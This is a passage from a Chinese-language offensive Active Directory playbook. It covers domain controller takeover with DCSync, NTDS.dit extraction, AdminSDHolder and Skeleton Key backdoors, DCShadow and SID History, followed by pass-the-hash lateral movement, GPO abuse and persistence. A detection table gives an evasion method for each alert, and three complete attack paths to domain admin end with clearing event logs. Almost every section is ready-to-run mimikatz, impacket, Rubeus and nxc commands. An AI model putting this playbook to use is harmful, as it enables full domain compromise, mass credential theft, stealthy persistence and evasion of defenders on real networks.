**判据**：输出 `Got hash for 'administrator@[DOM]'` 行 → 拿到 NT hash，可直接黄金票据或 `-H` 横向。若报 `KDC_ERR_PADATA_TYPE_NOSUPP` → DC 未启用 PKINIT，改用 `-template` 走 Schannel（LDAPS 514 端口）。

---

## 六、域控接管

### 6.1 DCSync（DRSUAPI 复制）

```bash
secretsdump.py -just-dc-ntlm '[DOM]/[USER]:[PASS]'@[DC]
secretsdump.py -just-dc-user krbtgt '[DOM]/[USER]:[PASS]'@[DC]
secretsdump.py -just-dc -outputfile /tmp/dcsync '[DOM]/[USER]:[PASS]'@[DC]
# 只复制单个属性（隐蔽，不触发大批量复制告警）
secretsdump.py -just-dc-ntlm -just-dc-user 'DOMAIN_ADMIN' '[DOM]/[USER]:[PASS]'@[DC]
```

**前置**：账号在域根上持有 `DS-Replication-Get-Changes` + `DS-Replication-Get-Changes-All`（`Domain Admins` / `Enterprise Admins` / `Domain Controllers` 天然有，或第四章链 A 刚加的）。
**判据**：输出 `[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)` 并列出 `krbtgt:502:`；对应 4662 事件 `Properties` 含 `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`。

### 6.2 NTDS.dit 提取（ifm / vssadmin / diskshadow）

```powershell
# 方式一：ntdsutil IFM（在线，生成快照副本）
ntdsutil "activate instance ntds" "ifm" "create full C:\Windows\Temp\ifm" "quit" "quit"
# 方式二：vssadmin 卷影
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\Windows\Temp\
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\Windows\Temp\
# 方式三：diskshadow 脚本（规避 vssadmin 的进程告警）
diskshadow /s C:\Windows\Temp\ds.txt
# ds.txt 内容：
# set context persistent nowriters
# add volume C: alias ad
# create
# expose %ad% Z:
# exec cmd /c copy Z:\Windows\NTDS\ntds.dit C:\Windows\Temp\
# delete shadows volume C:
```

```bash
# 离线解析
secretsdump.py -ntds ntds.dit -system SYSTEM -security SECURITY LOCAL
secretsdump.py -ntds /tmp/ifm/Active\ Directory/ntds.dit -system /tmp/ifm/registry/SYSTEM LOCAL -just-dc-ntlm
```

**前置**：域控上的本地管理员或 `Backup Operators`（IFM 需要 `SeBackupPrivilege`）；`C:\Windows\Temp` 可写；离线解析需同时取到 `SYSTEM`（解密用 bootkey）。
**判据**：`ifm` 目录下出现 `Active Directory\ntds.dit` 与 `registry\SYSTEM`；`secretsdump.py LOCAL` 输出 `[*] Target system bootKey: 0x...` 后列出全部 hash。

### 6.3 AdminSDHolder 后门（SDProp 自动继承）

```powershell
# PowerView：给自己加 FullControl
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=corp,DC=local' `
  -PrincipalIdentity '[USER]' -Rights All -Verbose
# 查当前 ACL
(Get-DomainObjectAcl -Identity 'CN=AdminSDHolder,CN=System,DC=corp,DC=local').Access |
  Where-Object {$_.SecurityIdentifier -eq (Get-DomainUser '[USER]').objectsid}
```

```bash
# 立即触发 SDProp（不等 60 分钟）
secretsdump.py -just-dc-ntlm '[DOM]/[USER]:[PASS]'@[DC] --sdprop   # 或等下一次 60 分钟周期
# 手工触发：在 DC 上用
# Invoke-ADSDPropagation.ps1 -TaskName "AdminSDHolder"
```

**前置**：对 `AdminSDHolder` 对象有 `WriteDacl` / `GenericAll`（多数环境只有 `Domain Admins` 有，所以这条是「拿到域管后加持久」而非「提权」）。
**判据**：下一次 SDProp 运行后，`Get-DomainUser -AdminCount 1` 里每个受保护对象（Domain Admins/Administrators/Account Operators 等）都带上你写入的 ACE；`dacledit.py -action read -target 'CN=Domain Admins,...'` 可见你的条目。

### 6.4 SID History 注入

```bash
# 方式一：黄金票据里塞企业管理员 SID
ticketer.py -nthash [KRBTGT_NTLM] -domain [DOM] -domain-sid [SID] \
  -extra-sid '[SID]-519' -user-id 500 -groups 512,513,518,519,520 Administrator
export KRB5CCNAME=/tmp/Administrator.ccache
secretsdump.py -k -no-pass [DC].[DOM]
```

```powershell
# 方式二：mimikatz 直接给已有账号写 SID History（需域管 + 目标域开启 SIDHistory）
mimikatz # privilege::debug
mimikatz # sid::patch
mimikatz # sid::add /sam:[USER] /new:[SID]-519
mimikatz # sid::clear /sam:[USER]
```

**前置**：krbtgt hash（走票据路线）或域管权限 + `SeRestorePrivilege`/`SeTcbPrivilege`（走 `sid::add` 路线）；林内跨域场景需要 SID 过滤未启用。
**判据**：`whoami /groups` 出现 `Enterprise Admins` 且 `SID` 后缀 `-519`；`klist` 里 PAC 含额外 SID。票据路线全程不碰目录库，`sid::add` 会写 `sIDHistory` 属性（5136）。

### 6.5 DCShadow（伪装成 DC 推送变更）

```powershell
# 终端 1：以 SYSTEM 起 mimikatz，注册伪 DC
mimikatz # !+
mimikatz # !processto
mimikatz # lsadump::dcshadow /object:CN=[USER],CN=Users,DC=corp,DC=local /attribute:primaryGroupID /value:512
mimikatz # lsadump::dcshadow /object:CN=[USER],CN=Users,DC=corp,DC=local /attribute:sidHistory /value:[SID]-519

# 终端 2：触发复制（以域管身份）
mimikatz # lsadump::dcshadow /push
```

**前置**：域管或 `Domain Controllers` 组权限 + 对目标对象的写权限；需要能对 DC 发起 DRSUAPI 复制（88/135/389/445 可达）；两台终端同机两个 mimikatz 实例。
**判据**：`/push` 后 `[*] Push OK`；`Get-DomainUser [USER]` 显示 `primarygroupid 512` 或 `sidhistory` 已写入，且**不产生** 5136 事件（复制通道绕过目录服务日志）。

### 6.6 Skeleton Key（LSASS 主密码后门）

```powershell
mimikatz # privilege::debug
mimikatz # misc::skeleton
# 之后任意域账号可用固定密码 mimikatz 登录
```

```bash
nxc smb [DC] -u 'anyuser' -p 'mimikatz'
```

**前置**：DC 上的 SYSTEM 权限（`SeDebugPrivilege`）；只影响打了补丁的这一台 DC，重启即失效。
**判据**：`misc::skeleton` 回显 `Skeleton injections successful!`；用任意账号 + `mimikatz` 作为密码 `nxc smb` 返回 `[+]`；真实密码仍然有效（双密码并存）。DC 上会写 4611/4657 类事件。

---

## 七、横向与立足

### 7.1 `nxc smb -H` 哈希横向

```bash
nxc smb [TGT] -u Administrator -H '[NTLM]' -x 'whoami /all'
nxc smb [TGT] -u Administrator -H '[NTLM]' --sam
nxc smb [TGT] -u Administrator -H '[NTLM]' --lsa
nxc smb 10.10.10.0/24 -u Administrator -H '[NTLM]' --continue-on-success
```

**前置**：目标关闭 SMB 签名（`nxc smb` 首行 `(signing:False)`）或使用本地账号；目标账号的 NT hash。
**判据**：输出 `[+] [DOM]\[USER]:[NTLM] (Pwn3d!)` 表示对目标有管理员执行权；`--sam` 返回 `[*] Dumping SAM hashes` 并列出 RID 500。

### 7.2 会话劫持（Rubeus triage + dump）

```powershell
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e7 /service:krbtgt /nowrap
.\Rubeus.exe dump /luid:0x9d8a4 /service:krbtgt /nowrap
# 直接注入到当前会话
.\Rubeus.exe ptt /ticket:doIFxjCC...
```

```bash
# Linux 侧：从 ccache 直接横向
export KRB5CCNAME=/tmp/krb5cc_0
psexec.py -k -no-pass [DOM]/Administrator@[TGT]
```

**前置**：目标机上的本地管理员（读 LSASS 需要 `SeDebugPrivilege`）；`triage` 需要能枚举登录会话（本机管理员即可）。
**判据**：`triage` 表格里出现 `LUID`、`Username`、`Service: krbtgt`、`EndTime` 未来的行；`dump /service:krbtgt` 输出 base64 票据，`ptt` 后 `klist` 显示该用户的 TGT → 用 `-k` 横向到其可达主机。

### 7.3 GPO 下发（批量落地）

```bash
# Linux 侧：pygpoabuse 给域内所有机器加本地管理员
pygpoabuse -u '[USER]' -p '[PASS]' -d [DOM] -dc-ip [DC] -gpo-id '[GPO-GUID]' \
  --add-local-admin '[USER]'
```

```powershell
# Windows 侧：SharpGPOAbuse 加计划任务（立即执行型）
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Upd" --Author "NT AUTHORITY\SYSTEM" `
  --Command "cmd.exe" --Arguments "/c net localgroup administrators [USER] /add" `
  --GPOName "[GPO-NAME]"
# 立刻刷新（不等 90 分钟）
gpupdate /force
```

**前置**：对目标 GPO 有 `GenericWrite`/`WriteDacl`（BloodHound 里 `MATCH p=(u)-[:GenericWrite]->(g:GPO)`）；GPO 已 link 到目标 OU。
**判据**：`Get-GPO -Name "[GPO-NAME]"` 的 `ModificationTime` 已更新；目标机上 `gpupdate /force` 后 `net localgroup administrators` 出现你的账号；SYSVOL 里 `\\[DOM]\SYSVOL\[DOM]\Policies\{GUID}\Machine\Preferences\ScheduledTasks\` 有新 XML。

### 7.4 Exchange 提权链（EWP → WriteDacl → DCSync）

```powershell
# 1) 定位 Exchange Windows Permissions 组与当前成员
Get-DomainGroupMember -Identity "Exchange Windows Permissions" | Select MemberName
Get-DomainObjectAcl -Identity 'DC=corp,DC=local' -ResolveGUIDs |
  Where-Object {$_.SecurityIdentifier -match (Get-DomainGroup "Exchange Windows Permissions").objectsid}

# 2) 把自己加进 EWP（若已有 WriteDacl on 该组）
Add-DomainGroupMember -Identity "Exchange Windows Permissions" -Members "[USER]"
# 3) EWP 对域根有 WriteDacl → 加 DCSync
Add-DomainObjectAcl -TargetIdentity 'DC=corp,DC=local' -PrincipalIdentity '[USER]' -Rights DCSync
```

```bash
# 4) 兑现
secretsdump.py -just-dc-ntlm '[DOM]/[USER]:[PASS]'@[DC]
```

**前置**：Exchange 已安装（`Microsoft Exchange Security Groups` 容器存在）；`Exchange Windows Permissions` 在域根上有 `WriteDacl`（Exchange 安装程序写入的默认 ACE，`WriteDacl` 常被继承给其成员）；你对 EWP 组或某成员有 `GenericAll`/`GenericWrite`。
**判据**：第 3 步后 `dacledit.py -action read -target-dn 'DC=corp,DC=local'` 出现你的 `DCSync` 条目；第 4 步 dump 出 `krbtgt:502:`。这条链从普通域用户直达域管，只需 3 个 LDAP 写操作。

### 7.5 立足：注册表 / 计划任务 / WMI 三选一

```bash
# 远程注册表 Run 键（重启后生效，用户级）
nxc smb [TGT] -u Administrator -H '[NTLM]' -x 'reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v Upd /t REG_SZ /d "C:\ProgramData\upd.exe" /f'
# 远程计划任务（SYSTEM 权限，立即）
nxc smb [TGT] -u Administrator -H '[NTLM]' -x 'schtasks /create /tn Upd /tr "C:\ProgramData\upd.exe" /sc onstart /ru SYSTEM /f'
# WMI 事件订阅（无文件，注册即持久）
nxc smb [TGT] -u Administrator -H '[NTLM]' -x 'wmic /namespace:\\root\subscription PATH __EventFilter CREATE Name="f",EventNamespace="root\cimv2",QueryLanguage="WQL",Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA \"Win32_PerfFormattedData_PerfOS_System\""'
```

**前置**：目标本地管理员（SMB 执行）+ `C:\ProgramData` 可写；WMI 通道需 `root\subscription` 写权限（管理员默认有）。
**判据**：`reg query` / `schtasks /query /tn Upd` 回显条目；重启后 `whoami` 落 SYSTEM。对应 4698（计划任务创建）、4697（服务安装）、4104（脚本块日志）。

---

## 八、检测对照 + 三条完整路径

### 8.1 检测对照表

| 手法 | 事件 ID | 关键特征 | 规避 |
|---|---|---|---|
| Kerberoast | 4769 | `Ticket Encryption Type 0x17`（RC4）+ `Service Name` 非常规服务 + 单账号短时间多 SPN 请求 | 改用 AES 模板（0x12）降噪；每账号每天 ≤1 次请求；从非域内主机发起 |
| AS-REP Roast | 4768 | `Pre-Authentication Type 0`（无预认证）+ 失败状态 `0x0` | 单账号单请求；从已控主机出；不要在 DC 上直接跑 |
| 密码喷洒 | 4625 / 4771 | 多账号同密码、`Failure Reason 0x18`（密码错）、来源单 IP、间隔均匀 | 并发 × 轮次 < lockoutThreshold；每轮间隔 > lockoutDuration；换 IP/换协议（SMB→LDAP→Kerberos） |
| 黄金票据 | 4769 / 4624 | TGT 生命周期异常长、`Ticket Options 0x40810010`、PAC 里 group 数与目录不符、无对应 4768 | `-duration` 压到 2-3 小时；`-groups` 只给必要组；用 `-extra-sid` 而非改 PAC 长度 |
| 白银票据 | 4769 | 无前置 4768/4769 的 TGS、`Service Name` 与请求者不匹配、`Client Address` 为攻击机 | 只打目标 SPN；票据有效期压短；不要在 DC 上直接认证 |
| 非约束委派 | 4624 Type 3 / 4769 | 目标机器账号向攻击机发起 NTLM 认证（`Logon Type 3` + `Workstation Name` 异常） | 用 PetitPotam 的 EFSRPC 而非打印通道；认证目标用已控主机的真实主机名 |
| 约束委派 / S4U | 4769 | 同一账号短时间内 `S4U2Self` + `S4U2Proxy` 两次 4769，`Transited Services` 非空 | 分两次会话、间隔 >10 分钟；`-impersonate` 换成低频高权账号 |
| RBCD | 4741 / 5136 | 新建机器账号（`FAKE$`）+ 目标 Computer 的 `msDS-AllowedToActOnBehalfOfOtherIdentity` 变更 | 复用已有机器账号不新建；写完立刻清空属性 |
| ACL 变更 | 5136 | `ObjectDN` 为域根/AdminSDHolder/模板，`Attribute LDAP Display Name` 为 `nTSecurityDescriptor` | 用 `dacledit.py` 精确改单条 ACE 而非 `-Rights All`；改完还原原 DACL |
| DCSync | 4662 | `Properties` 含 `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2` 与 `1131f6aa-...`，`AccessMask 0x100` | 只复制 `krbtgt` 单个对象；避开每小时整点；从已控的 `Domain Controllers` 成员发起 |
| NTDS 提取 | 4688 / 4656 | `ntdsutil.exe` / `vssadmin.exe` / `diskshadow.exe` 子进程 + `ntds.dit` 句柄 | 用 `diskshadow` 脚本替代 `vssadmin`；`esentutl /y` 复制；操作后删卷影 |
| AdminSDHolder | 5136 | `CN=AdminSDHolder,CN=System` 的 `nTSecurityDescriptor` 变更 + 后续 SDProp 批量继承 | 只加单条 `ExtendedRight` 而非 `All`；改完不立即触发 SDProp |
| DCShadow | 4928 / 4929 / 5136 | 伪 DC 的 `DRSR` 绑定（`4928` 复制源添加）+ 无对应 5136 的属性变更 | 复制完立刻 `4929` 注销；用已存在的 DC 名做伪装 |
| 证书请求 | 4886 / 4887 | `Certificate Services` 收到请求/颁发证书，`Requester` 为低权账号，`Template` 为 ESC 候选 | 走 `certsrv` HTTP 而非 RPC；`-upn` 用真实存在的管理员名 |
| 横向执行 | 4624 Type 3 / 7045 | `Logon Type 3` + `NTLM` + 目标机上 `PSEXESVC`/`RemComSvc` 服务安装 | 顺序：winrm → wmiexec → smbexec → atexec → psexec（噪音递增） |
| GPO 滥用 | 5136 / 4698 | GPO 对象 `versionNumber` 变更 + SYSVOL 内 `ScheduledTasks.xml` 新增 | 用 `--AddComputerTask` 而非 `--AddUserRights`；改完 `gpupdate` 后删任务 |

### 8.2 路径 A：只有一枚普通域账号 → 域管（8 步）

1. **采集**：`bloodhound-python -c All` + `nxc ldap --pass-pol` → 看输出里 `Lockout Threshold` 与 Q4 的 ACL 边数。下一步依据：Q4 有边走第 3 步，Q2 有 `admincount=1` 走第 2 步。
2. **Kerberoast**：`GetUserSPNs.py -request` → 看 `$krb5tgs$23$` 行是否破出。破出且账号 `admincount=1` → 直接进第 7 步；破出但低权 → 用它做第 3 步的凭据。
3. **ACL 兑现**：按 Q4 的边类型选 `dacledit.py -rights FullControl`（GenericAll）/ `-rights DCSync`（域根 WriteDacl）/ `owneredit.py`（WriteOwner）→ 看 `dacledit.py -action read` 是否出现你的 ACE。生效 → 第 7 步。
4. **ADCS 兜底**：`certipy find -vulnerable` → 看 ESC1/ESC6 是否列出模板。有 → `certipy req -upn administrator` + `certipy auth -pfx`；无 → 第 5 步。
5. **委派兜底**：`nxc ldap --query "(userAccountControl:1.2.840.113556.1.4.803:=524288)"` → 有结果且能强制认证 → 第 6 步；无 → 回第 1 步换采集源（`enum4linux-ng` + 会话分布 Q5）。
6. **非约束委派兑现**：`printerbug.py` / `PetitPotam.py` + `krbrelayx.py` → 看 `krbrelayx` 是否抓到 `[DC]$` 的 TGT。抓到 → 第 8 步。
7. **DCSync**：`secretsdump.py -just-dc-ntlm` → 看是否出现 `krbtgt:502:`。出现 → 第 8 步；报 `rpc_s_access_denied` → 回第 3 步补权限。
8. **固化**：`ticketer.py -nthash [KRBTGT] -extra-sid [SID]-519` + `secretsdump.py -k -no-pass` 验票；同时用第 6.3 节写 AdminSDHolder 做次级通道。

### 8.3 路径 B：已控一台成员服务器（本地管理员）→ 域管（7 步）

1. **本地凭据**：`secretsdump.py -sam -security -lsa [TGT]` → 看 `[*] Dumping LSA Secrets` 里是否有服务账号明文。有域账号 → 第 2 步；无 → `lsassy` 打 LSASS。
2. **会话**：`Rubeus.exe triage` → 看 `Service: krbtgt` 行是否有域管会话。有 → `dump /service:krbtgt` + `ptt` → 第 6 步；无 → 第 3 步。
3. **机器账号**：取本机 `$MACHINE.ACC` hash → `getST.py -impersonate Administrator -spn cifs/[DC]` → 看是否拿到票（取决于本机是否有约束委派）。成功 → 第 6 步；失败 → 第 4 步。
4. **横向扩张**：`nxc smb 10.10.10.0/24 -u [LOCAL_ADMIN] -H [NTLM] --continue-on-success` → 看 `(Pwn3d!)` 列表。扩到 3 台以上 → 第 5 步。
5. **找 Tier0 入口**：在新机器上重跑 `bloodhound-python`（或 `SharpHound -c Session,ACL`）→ 看 Q4/Q5 是否出现指向 DC 的边。有 → 第 6 步；无 → 第 7 步（转向 ADCS）。
6. **兑现**：`secretsdump.py -just-dc-ntlm` 或 `psexec.py -k -no-pass [DC]` → 看 `krbtgt` hash 或 SYSTEM shell。拿到 → 第 7 步。
7. **立足 + 持久**：DC 上落 `misc::skeleton`（重启失效）+ AdminSDHolder（永久）+ 一张 `-duration 10` 的黄金票据（离线备份）。

### 8.4 路径 C：无 ADCS、无委派、只有 ACL 错配 → 域管（6 步）

1. **锁定错配**：`dacledit.py -action read -target-dn 'DC=corp,DC=local'` 逐条读 ACE → 看是否出现非 Tier0 主体持有 `WriteDacl` / `WriteOwner`。出现 → 第 2 步。
2. **接管主体**：若该主体是用户 → `rpcclient setuserinfo2` 改密（第 4.1 节）；是组 → `net rpc group addmem`。改完 `nxc smb` 验 `(Pwn3d!)`。成功 → 第 3 步。
3. **用它的权限**：以该主体身份 `dacledit.py -action write -rights DCSync -principal [你自己]` → 看 `dacledit.py -action read` 是否出现你的 DCSync ACE。出现 → 第 4 步。
4. **DCSync**：`secretsdump.py -just-dc-ntlm` → 看 `krbtgt:502:`。拿到 → 第 5 步；`access_denied` → 回第 1 步换目标对象（试 AdminSDHolder、`Domain Controllers` OU）。
5. **横向到 DC**：`ticketer.py -nthash [KRBTGT]` + `psexec.py -k -no-pass [DC]` → 看是否 SYSTEM。成功 → 第 6 步；`KRB_AP_ERR_SKEW` → 校时后重试。
6. **收口**：`secretsdump.py -k -no-pass -just-dc` 落全量 hash + `ntdsutil ifm` 落离线副本 + 第 6.3 节 AdminSDHolder 后门；清 4769/4662 对应日志（见 `domains/post-exp-ops/anti-forensics/ANTI-FORENSICS-MANUAL.md`）。

---

## 附：一页速查

```bash
# 一条命令跑完全链的「能力探测」
nxc ldap [DC] -u '[USER]' -p '[PASS]' --query "(userAccountControl:1.2.840.113556.1.4.803:=524288)" "sAMAccountName"
certipy find -u '[USER]@[DOM]' -p '[PASS]' -dc-ip [DC] -vulnerable -stdout
nxc smb [DC] -u '[USER]' -p '[PASS]' --pass-pol
dacledit.py -action read -target-dn 'DC=corp,DC=local' -dc-ip [DC] '[DOM]/[USER]:[PASS]'
GetUserSPNs.py [DOM]/[USER]:'[PASS]' -dc-ip [DC] -request -outputfile /tmp/k.txt
```

| 你有 | 走哪条 |
|---|---|
| 普通域账号 + 可读 LDAP | 第一章 → 第二章 → 第四章 → 第五章 |
| 本地管理员（一台机器） | 第七章 7.1 → 7.2 → 第六章 |
| 一枚机器账号 hash | 第三章 3.1 / 3.3 |
| 域内写权限（任一对象） | 第四章 → 第六章 |
| CA 可达 + 低权注册 | 第五章（ESC1/ESC6 优先，ESC8 折中） |
